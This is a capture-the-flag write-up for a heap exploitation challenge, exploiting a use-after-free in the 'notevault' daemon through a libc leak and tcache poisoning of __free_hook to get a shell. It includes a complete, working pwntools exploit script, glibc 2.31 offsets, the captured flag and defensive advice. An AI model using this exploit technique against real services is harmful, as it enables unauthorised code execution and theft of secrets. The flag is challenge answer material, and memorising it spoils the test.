# Notes to Self — use-after-free → tcache poisoning → `__free_hook` → shell

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Trust Exploited |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Proficient · 130 pts |
| **Target** | `10.5.54.205:9001` — notevault (16-slot menu heap daemon) |
| **Flag** | `FLAG{a9f3c1e07d2b46f85c9a01e3d7b4f620}` |

**Print edition:** [`pdf/notes-to-self.pdf`](../pdf/notes-to-self.pdf)


## TL;DR

`notevault` is a 16-slot menu heap program (`Add`/`View`/`Edit`/`Delete`) that guards a consignment
provisioning secret. `Delete` calls `free()` on a note's content but never clears the slot's pointer
*or* its in-use flag, so a freed chunk stays fully readable and writable through `View` and `Edit` —
a use-after-free with both primitives. We leak the libc base from the unsorted bin, poison the `0x50`
tcache bin with two chunks (a single free silently fails — the count gate), overwrite `__free_hook`
with `system`, and `free()` a chunk holding `/bin/sh`. The resulting shell (uid 999) reads
`/srv/vault/.bootstrap_secret`.

## The brief

> Saltmarsh Freight Registry sits on the Freight Corridor — the Relay's physical spine, the freight
> network that carries The Broadcaster's hardware and launders payment through forged cargo paperwork.
> On its port-operations network runs a consignment note vault daemon, the service that stamps
> provisioning secrets onto every shipment the Relay sends down the line, and the campaign identifier
> you pulled from Veloris Dynamics is all over its consignment logs. ANCHOR wants that secret in the
> taskforce's hands before the next consignment moves. Connect to the target service at TCP :9001,
> recover the provisioning secret it guards, and submit it in the format `FLAG{example_here}`.

**Flag format:** `FLAG{32hexcharacters}` · **Skills:** heap exploitation, use-after-free, tcache poisoning, libc leak

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.5.54.205:9001` (TCP) |
| Service | `notevault` — stripped x86-64 PIE ELF, 14,472 bytes, forked per connection via `socat …,su=vault` |
| Supplied artefacts | `notevault` binary + `libc.so.6` (Ubuntu GLIBC 2.31-0ubuntu9.18) |
| Credentials | none — anonymous network access; post-exploit shell runs as `vault` (uid 999) |

The binary and its *exact* running libc were both handed over, which made the whole exploit
deterministic: every offset we would need was computable offline, and only the single libc base had to
be leaked at runtime.

## Attack chain at a glance

```text
 [1] Menu heap daemon        16 slots of {ptr,size,inuse} at .bss:0x4040
      │  Delete calls free() but never clears ptr or inuse  →  UAF read + write
      ▼
 [2] Unsorted-bin leak       guard / 0x430 / guard, free the middle, View it
      │  → main_arena+0x60 (0x1ecbe0)  →  libc base
      ▼
 [3] tcache poison           0x50 bin needs TWO frees before tcache_get (2.31 count gate)
      │  fd → __free_hook (0x1eee48)
      ▼
 [4] __free_hook = system    0x52290 ; then free a chunk holding "/bin/sh"
      └─▶ uid 999 vault → cat /srv/vault/.bootstrap_secret
          FLAG{a9f3c1e07d2b46f85c9a01e3d7b4f620}
```

## Reconnaissance

1. Identify the binary and its mitigations.

```bash
$ file notevault
notevault: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=1057da24..., stripped

$ readelf -dW notevault | grep -E 'BIND_NOW|FLAGS'
(FLAGS) BIND_NOW, (FLAGS_1) NOW PIE
```

**Read:** `BIND_NOW` plus `GNU_RELRO` means the GOT is read-only — the classic `free@got` overwrite is
off the table before we start.

2. Pull the menu vocabulary and imports.

```bash
$ strings -a notevault | head
1) Add / 2) View / 3) Edit / 4) Delete / 5) Exit
Index: / Bad index / Slot occupied / Size: / Bad size / Alloc failed / Content: / Invalid
```

**Read:** a plain heap challenge. The imports (`malloc`, `free`, `read`, `write`, `printf`, `puts`,
`scanf`, `getchar`, `setvbuf`) contain no `system` or `execve`, so any shell has to come from libc.

3. Recover the layout. On the arm64 Kali host `objdump` refused this x86-64 ELF, so we used radare2
with an explicit architecture, which named six functions (`main`, a drain helper, `Add`, `View`,
`Edit`, `Delete`) and located the slot table in `.bss` at `0x4040` — 24 bytes per slot
(`ptr`, `size`, `inuse`), indexes 0–15.

## The investigation

### Hypothesis 1 — overwrite the GOT via `free@got`

Full RELRO killed this immediately: the GOT is mapped read-only and `BIND_NOW` means it is already
resolved. With no `system` import and a locked GOT, the target had to be a hook or FSOP.

### Hypothesis 2 — the bug is in `Delete`

`Delete` compiles to exactly one `call sym.imp.free` on `slot[idx].ptr`, with no store back to the
table. `View`/`Edit` only test `inuse == 1`. So after `Delete(n)` the chunk sits in the allocator's
free lists *and* remains reachable for a sized read and a sized write. That is a full UAF — no heap
grooming, no double-free, no overflow.

### Hypothesis 3 — leak libc from the unsorted bin, then hit `__free_hook`

glibc 2.31 still reads `__free_hook` inside `free()`. A freed chunk not adjacent to `top` lands in the
unsorted bin with `fd`/`bk` pointing at `main_arena + 0x60 = 0x1ecbe0`. This plan survived — but two
of its steps had traps we hit in sequence.

### Hypothesis 4 — FSOP instead of a hook

With Full RELRO and no `system` import, the other classic glibc 2.31 path is File Stream Oriented
Programming — forging an `_IO_FILE` on the heap so an `fwrite`/`fflush` follows a fake vtable. We
discarded it: the UAF already gave us a sized read *and* a sized write at a chosen size, and
`__free_hook` was still honoured by this exact libc, so the hook was the simplest reliable target, not
the most sophisticated. The decision was pragmatic — shortest path with the fewest assumptions about
internal `_IO_` structures.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Overwrite `free@got` / `printf@got` | GOT is read-only under Full RELRO | Hook/FSOP target only |
| Single `0x40` free, poison `fd`, malloc twice | Second malloc came from `top`; `system` written to a normal heap chunk, `__free_hook` untouched, no shell | tcache count gates the fast path — one free is not enough |
| Re-point `__free_hook` at `puts`, free `/bin/sh` | Nothing printed; freed chunk showed tcache `fd=0`, `key=tcache` (free's own writes) | `free()` ran but never consulted the hook — a count/allocator bug, not a wrong libc |

The pattern was that the *primitive* was sound but our mental model of the allocator was one
detail short. Each failure was fixed by reading glibc more carefully rather than by changing approach.

## The breakthrough

The decisive observation was that `tcache_get()` in `__libc_malloc` is only reached when
`tcache->counts[tc_idx] > 0`. A single-freed chunk leaves the count at 1; the first `malloc` pops it
(count → 0), and the *second* `malloc` falls through to `top` — so the "poison `fd`, malloc twice"
recipe silently writes our payload to an ordinary chunk instead of the hook. Freeing **two** chunks
into the bin (count 2, head first) and poisoning the head's `fd` makes the second `malloc` return
`__free_hook` itself. Separately, the 2.31 build lacks the `aligned_OK()` check, so `__free_hook`'s
8-mod-16 address is served as-is.

## Exploitation

### Step 1 — libc leak from the unsorted bin

A chunk freed while adjacent to `top` consolidates into `top` and never reaches the unsorted bin, so we
sandwich the big chunk between guards:

```python
add(0, 0x20,  b'a'*0x20)      # guard before
add(1, 0x430, b'A'*0x430)     # 0x440 chunk — unsorted-bin sized, above the tcache ceiling
add(2, 0x20,  b'b'*0x20)      # guard after -> prevents top consolidation
delete(1)
leak = u64(view(1, 0x430)[:8])
libc = leak - 0x1ecbe0         # main_arena + 0x60
```

Observed live: `libc leak = 0x7fcbb43bbbe0`, base `0x7fcbb41cf000` — page-aligned, and the low 12 bits
agreeing with `0xbe0` is a free end-to-end check on the offset.

### Step 2 — tcache poisoning to `__free_hook`

```python
add(4, 0x40, b'D'*0x40)       # chunk A
add(5, 0x40, b'E'*0x40)       # chunk B
delete(5); delete(4)          # entries: A -> B ; count = 2
edit(4, p64(free_hook) + b'F'*0x38)   # A->fd = &__free_hook  (A is the head)
add(6, 0x40, b'G'*0x40)       # pops A, entries = &__free_hook, count = 1
add(8, 0x40, p64(system) + b'H'*0x38) # pops __free_hook -> writes system
```

`add(8)`'s `read()` lands directly on `__free_hook`, so no second poisoning round is needed.

### Step 3 — trigger `system("/bin/sh")`

The `/bin/sh` chunk is prepared at the start in a *different* size class (`0x20` request → `0x30`
chunk, tcache bin 1) so it never collides with the corrupted `0x50` bin:

```python
add(7, 0x20, b'/bin/sh\x00' + b'Z'*0x18)
...
delete(7)      # free() -> __free_hook == system -> system("/bin/sh")
```

The shell is the service's own socket, running as the unprivileged `vault` account:

```text
$ id
uid=999(vault) gid=999(vault) groups=999(vault)
```

### Step 4 — read the provisioning secret

```text
$ ls -la /srv/vault
-r-------- 1 vault vault 38 ... .bootstrap_secret
$ cat /srv/vault/.bootstrap_secret
FLAG{a9f3c1e07d2b46f85c9a01e3d7b4f620}
```

`/entrypoint.sh` documents both the location and the obfuscation: the flag is base64-embedded so no
lab source holds the literal, decoded into a `0400` file at container start, and each forked service
drops to `vault` via `socat …,su=vault`.

### Full exploit

```python
#!/usr/bin/env python3
from pwn import *
context.log_level = 'error'
HOST, PORT = '10.5.54.205', 9001
MAIN_ARENA_LEAK = 0x1ecbe0      # main_arena (0x1ecb80) + 0x60
FREE_HOOK       = 0x1eee48      # Ubuntu GLIBC 2.31-0ubuntu9.18
SYSTEM          = 0x52290

def add(io, idx, size, data):
    io.recvuntil(b'> '); io.send(b'1\n'); io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())
    io.recvuntil(b'Size: '); io.send(f'{size}\n'.encode()); io.recvuntil(b'Content: ')
    assert len(data) == size
    io.send(data); io.recvuntil(b'OK\n')
def view(io, idx, size):
    io.recvuntil(b'> '); io.send(b'2\n'); io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())
    return io.recvn(size)
def edit(io, idx, data):
    io.recvuntil(b'> '); io.send(b'3\n'); io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())
    io.recvuntil(b'Content: '); io.send(data); io.recvuntil(b'OK\n')
def delete(io, idx):
    io.recvuntil(b'> '); io.send(b'4\n'); io.recvuntil(b'Index: '); io.send(f'{idx}\n'.encode())

io = remote(HOST, PORT)
add(io, 0, 0x20,  b'a'*0x20)
add(io, 1, 0x430, b'A'*0x430)
add(io, 2, 0x20,  b'b'*0x20)
add(io, 7, 0x20,  b'/bin/sh\x00' + b'Z'*0x18)   # different size class
delete(io, 1)
libc = u64(view(io, 1, 0x430)[:8]) - MAIN_ARENA_LEAK
assert libc & 0xfff == 0
add(io, 3, 0x430, b'C'*0x430)                   # reclaim the big chunk
free_hook, system = libc + FREE_HOOK, libc + SYSTEM
add(io, 4, 0x40, b'D'*0x40)                     # A
add(io, 5, 0x40, b'E'*0x40)                     # B
delete(io, 5); delete(io, 4)                    # count = 2, head = A
edit(io, 4, p64(free_hook) + b'F'*0x38)         # A->fd = __free_hook
add(io, 6, 0x40, b'G'*0x40)                     # pop A
add(io, 8, 0x40, p64(system) + b'H'*0x38)       # pop __free_hook, write system
delete(io, 7)                                   # system("/bin/sh")
sleep(0.4)
io.send(b'cat /srv/vault/.bootstrap_secret\n')
sleep(1.5)
print(io.recvrepeat(3).decode(errors='replace'))
```

## Capturing the flag

```text
FLAG{a9f3c1e07d2b46f85c9a01e3d7b4f620}
```

We validated it three ways: the format matches `FLAG{32hexcharacters}`, the length is exactly 32 hex
digits, and the same value decodes from the base64 string in `/entrypoint.sh`
(`RkxBR3thOWYzYzFlMDdkMmI0NmY4NWM5YTAxZTNkN2I0ZjYyMH0=`), so the live `cat` and the deployment
script agree — it is not a decoy.

## How we solved it — reasoning

- **The binary told us the design before the first packet.** `strings` printed the menu; `readelf -d`
  printed `BIND_NOW`. Full RELRO eliminated `free@got`/`printf@got` immediately, so the target had to
  be a hook (`__free_hook`, alive in 2.31) or FSOP. The bundled `libc.so.6` confirmed `free()` still
  dispatches through the hook.
- **The bug is what is *missing* after the `free`.** The slot is a `{ptr, size, inuse}` struct; `Delete`
  has no NULL-out and no in-use clear. That is a UAF read (`View` re-`write`s the whole freed chunk,
  size still known) and a UAF write (`Edit` re-`read`s `size` bytes into it).
- **We pre-empted the first leak failure.** A fresh chunk adjacent to `top` consolidates on `free`, so
  the trailing guard is what forces the `0x440` chunk into the unsorted bin; the observed `0x...be0`
  then validated the `0x1ecbe0` offset because only the correct value yields a page-aligned base.
- **The first poison attempt silently did nothing.** After one `malloc` the count hit 0 and the second
  `malloc` came from `top`. The `puts`-canary test (free a `/bin/sh` chunk with the hook pointed at
  `puts`, observe nothing printed while the freed chunk shows tcache `fd=0`/`key=tcache`) proved
  `free()` ran but never consulted the hook — sending us back to the allocator, not to a libc mismatch.
- **`read()` semantics were part of the contract.** Each `Content:` prompt is one `read(0, ptr, size)`,
  so every payload must be delivered as exactly `size` bytes in a single `send` — a split write leaves
  the daemon blocked mid-`read` and desyncs the menu.
- **Post-exploitation was trivial by comparison.** `/entrypoint.sh` documents both the secret's
  location and its obfuscation (base64 so the literal never sits in frozen lab sources), and
  `socat …,su=vault` explains why the shell is uid 999 yet still able to read the `0400` file owned by
  `vault`. The base64 in the entrypoint decodes to the same value the live `cat` returned, so there is
  no ambiguity about the flag being a decoy.

## Traps and gotchas

- **Single-free poisoning fails silently** — the tcache count gates the fast path; free two chunks.
- **`__free_hook` (0x1eee48) is 8-mod-16.** It works because this 2.31 build has no `aligned_OK()`
  check; on glibc ≥ 2.32 target `__free_hook - 8` instead.
- **Keep `/bin/sh` in a different bin.** Re-entering the corrupted `0x50` bin after the count underflows
  turns the next malloc in that class into a NULL dereference.
- **A chunk adjacent to `top` merges into it** — the trailing guard is mandatory for the unsorted leak.
- **Short `read` desyncs the menu** — always send exactly `size` bytes, with `send` not `sendline`.
- **No x86 disassembly from the arm64 host's `objdump`** — use `r2 -q -a x86 -b 64`.

## Defending against this

- **Clear the slot on delete.** Set `slot[idx].ptr = NULL` and `slot[idx].inuse = 0` immediately after
  `free()` — the entire UAF disappears and neither `View` nor `Edit` can reach freed memory.
- **Keep a note's length in the slot and bound both `read` and `write` to it**, rather than trusting a
  stored size that survives the free.
- **Move off glibc's compatibility hooks.** `__free_hook`/`__malloc_hook` were removed in glibc 2.34;
  running a current libc removes the overwrite target this exploit depends on.
- **Drop the setuid/`su=vault` layer between the socket and the secret.** The daemon only needs a
  *different* unprivileged uid than the file owner to keep the secret out of reach; better, don't run
  the listener as a user that can read the secret at all — gate it behind a short-lived token handoff.
- **Bind to a loopback control socket** rather than an anonymous TCP port on the yard network, and
  require mutual TLS so an unauthorised client never reaches the menu.

## Appendix — IOC table

| Indicator | Value |
|---|---|
| Service | `notevault` on `10.5.54.205:9001` |
| libc | Ubuntu GLIBC 2.31-0ubuntu9.18 (`main_arena+0x60=0x1ecbe0`, `__free_hook=0x1eee48`, `system=0x52290`) |
| Secret path | `/srv/vault/.bootstrap_secret` (uid 999, mode 0400) |
| Decoded flag | `FLAG{a9f3c1e07d2b46f85c9a01e3d7b4f620}` |

## Tags

`heap`, `pwn`, `use-after-free`, `tcache-poisoning`, `glibc-2.31`, `free-hook`, `libc-leak`,
`unsorted-bin`, `binary-exploitation`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.5.54.205`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
